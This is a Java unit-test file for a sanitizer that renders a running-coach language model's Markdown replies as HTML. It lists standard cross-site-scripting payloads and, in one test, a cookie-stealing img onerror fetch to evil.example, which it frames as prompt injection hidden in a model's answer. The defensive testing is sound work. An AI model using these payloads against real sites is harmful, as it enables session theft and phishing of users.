package app.myono.service;

import static org.assertj.core.api.Assertions.assertThat;

import org.junit.jupiter.api.DisplayName;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.params.ParameterizedTest;
import org.junit.jupiter.params.provider.ValueSource;

/**
 * Sanitizer tests (spec §13.4).
 *
 * <p>These are the tests that decide whether a language model can be turned into a cross-site
 * scripting vector. The payloads below are the standard ones, and they are checked against the
 * real renderer rather than a mock, because the risk lives in the interaction between the Markdown
 * converter and the sanitizer.
 */
class CoachReplyRendererTest {

    private final CoachReplyRenderer renderer = new CoachReplyRenderer();

    @ParameterizedTest
    @DisplayName("no known XSS payload survives rendering")
    @ValueSource(strings = {
            "<script>alert(1)</script>",
            "<img src=x onerror=\"alert(1)\">",
            "<svg/onload=alert(1)>",
            "<iframe src=\"https://evil.example\"></iframe>",
            "<a href=\"javascript:alert(1)\">click</a>",
            "<div style=\"background:url(javascript:alert(1))\">x</div>",
            "<body onload=alert(1)>",
            "<input onfocus=alert(1) autofocus>",
            "<object data=\"data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==\"></object>",
            "<form action=\"https://evil.example\"><button>Send</button></form>",
    })
    void stripsScriptVectors(String payload) {
        String html = renderer.toSafeHtml(payload);

        // Checking for the substring "onerror" would be the wrong test: the sanitizer may keep the
        // word as escaped text (&lt;svg/onload&#61;...&gt;), which is harmless - a browser renders
        // it as characters, not as an attribute. What matters is the structure: which elements
        // survive, and whether any attribute survives at all.
        assertThat(elementsIn(html)).isSubsetOf(ALLOWED_ELEMENTS);
        assertThat(html).as("no element may keep any attribute").doesNotMatch("(?s).*<\\w+\\s+[^>]*>.*");
    }

    /** Elements our policy permits; anything else must have been removed. */
    private static final java.util.Set<String> ALLOWED_ELEMENTS = java.util.Set.of(
            "p", "br", "em", "strong", "code", "pre", "blockquote",
            "ul", "ol", "li", "h4", "h5", "h6", "table", "thead", "tbody", "tr", "th", "td");

    /** @return the tag names actually present in the rendered HTML */
    private static java.util.Set<String> elementsIn(String html) {
        java.util.regex.Matcher matcher =
                java.util.regex.Pattern.compile("<\\s*/?\\s*([a-zA-Z][a-zA-Z0-9]*)").matcher(html);
        java.util.Set<String> found = new java.util.HashSet<>();
        while (matcher.find()) {
            found.add(matcher.group(1).toLowerCase(java.util.Locale.ROOT));
        }
        return found;
    }

    @Test
    @DisplayName("a payload smuggled inside Markdown is stripped too")
    void stripsPayloadInsideMarkdown() {
        // Prompt injection would not arrive as bare HTML; it would look like an ordinary answer
        // with something hidden in it.
        String reply = """
                Good session today.

                <img src=x onerror="fetch('https://evil.example?c='+document.cookie)">

                Your pace improved by 8 s/km.
                """;

        String html = renderer.toSafeHtml(reply);

        assertThat(html).doesNotContainIgnoringCase("onerror");
        assertThat(html).doesNotContainIgnoringCase("evil.example");
        assertThat(html).contains("Your pace improved");
    }

    /** «4. **#### Come proteggerti**» in chat (01/10): dentro al grassetto i cancelletti restavano a schermo. */
    @Test
    @DisplayName("i cancelletti di un titolo dentro al grassetto non arrivano a schermo, un titolo vero resta")
    void headingMarksInsideBoldAreDropped() {
        String html = renderer.toSafeHtml("4. **#### Come proteggerti**\n\n#### Riscaldamento");

        assertThat(html).doesNotContain("#").contains("<strong>Come proteggerti</strong>")
                .contains("<h4>Riscaldamento</h4>");
    }

    /**
     * Luca, 03/11, cerchiando «Risultato e obiettivo», «Perché serve recuperare», «Cosa fare adesso» nella risposta in home:
     * *«Le parole e frasi importanti è quello che dovrebbero essere un titoletto del testo, in grassetto, e verifica che tutti
     * abbiano i : come il primo sennò non si capisce»*. Il grassetto in testa a un paragrafo o a una voce, seguito da altro
     * testo, è un titoletto: ha la sua classe (il peso dei titoli) e i due punti, una volta sola.
     */
    @Test
    @DisplayName("il grassetto in testa a un paragrafo è un titoletto: la sua classe e i due punti, una volta sola")
    void aLeadingBoldIsAHeading() {
        String html = renderer.toSafeHtml("""
                La settimana è in linea: il riposo va rispettato.

                **Risultato e obiettivo**
                Il 10 km di domenica in 47:41.

                **Perché serve recuperare**: il recupero è a 50.

                **Già detto:** niente.

                - **Sonno** 6h27
                - una **parola** in mezzo
                """);

        assertThat(html).contains("<p><strong class=\"coach-head\">Risultato e obiettivo:</strong>")
                .contains("<p><strong class=\"coach-head\">Perché serve recuperare:</strong> il recupero")
                .doesNotContain("recuperare:</strong>:")
                .contains("<strong class=\"coach-head\">Già detto:</strong> niente")
                .contains("<li><strong class=\"coach-head\">Sonno:</strong> 6h27</li>")
                .contains("una <strong>parola</strong> in mezzo")
                .contains("<p>La settimana è in linea:");
    }

    /**
     * Luca, 18/12, on «Myono dice»: <i>«È scritto male»</i> - «Settimana e gara:» was a heading, and the next point,
     * «Polpaccio e ginocchio Il fastidio…», stayed inside the paragraph before it, at the weight of the text and without
     * its colon. The model had put one line break between the two points, not a blank line.
     */
    @Test
    @DisplayName("un titoletto dopo un a capo solo è un paragrafo suo, con la classe e i due punti")
    void aHeadingAfterOneLineBreakIsItsOwnParagraph() {
        String html = renderer.toSafeHtml("""
                Non usare la mezza come test del polpaccio destro.

                **Settimana e gara:** La seduta di forza è già fatta.
                **Polpaccio e ginocchio** Il fastidio al polpaccio destro.
                """);

        assertThat(html).contains("<p><strong class=\"coach-head\">Settimana e gara:</strong> La seduta")
                .contains("<p><strong class=\"coach-head\">Polpaccio e ginocchio:</strong> Il fastidio")
                .doesNotContain("già fatta.\n<strong>");
    }

    @Test
    @DisplayName("ordinary coaching formatting is preserved")
    void keepsUsefulFormatting() {
        String markdown = """
                Your **pace** improved by 8 s/km.

                - Monday: easy run
                - Wednesday: intervals

                Keep `heart rate` under 150 bpm.
                """;

        String html = renderer.toSafeHtml(markdown);

        assertThat(html).contains("<strong>pace</strong>");
        assertThat(html).contains("<ul>");
        assertThat(html).contains("<li>Monday: easy run</li>");
        assertThat(html).contains("<code>heart rate</code>");
    }

    @Test
    @DisplayName("links become plain text rather than clickable")
    void doesNotEmitClickableLinks() {
        // A link chosen by a model that can be influenced through the athlete's own notes is a
        // phishing vector; the words are kept, the navigation is not (spec §7.8).
        String html = renderer.toSafeHtml("See [my site](https://evil.example) for details.");

        assertThat(html).doesNotContain("<a ");
        assertThat(html).doesNotContain("href");
        assertThat(html).contains("my site");
    }

    @Test
    @DisplayName("empty input produces empty output, not null")
    void handlesEmptyInput() {
        assertThat(renderer.toSafeHtml(null)).isEmpty();
        assertThat(renderer.toSafeHtml("   ")).isEmpty();
    }

    @Test
    @DisplayName("text that merely looks like markup is escaped, not executed")
    void escapesPlainTextThatLooksLikeHtml() {
        String html = renderer.toSafeHtml("My threshold is < 160 bpm and > 140 bpm.");

        assertThat(html).contains("&lt;").contains("&gt;");
    }
}
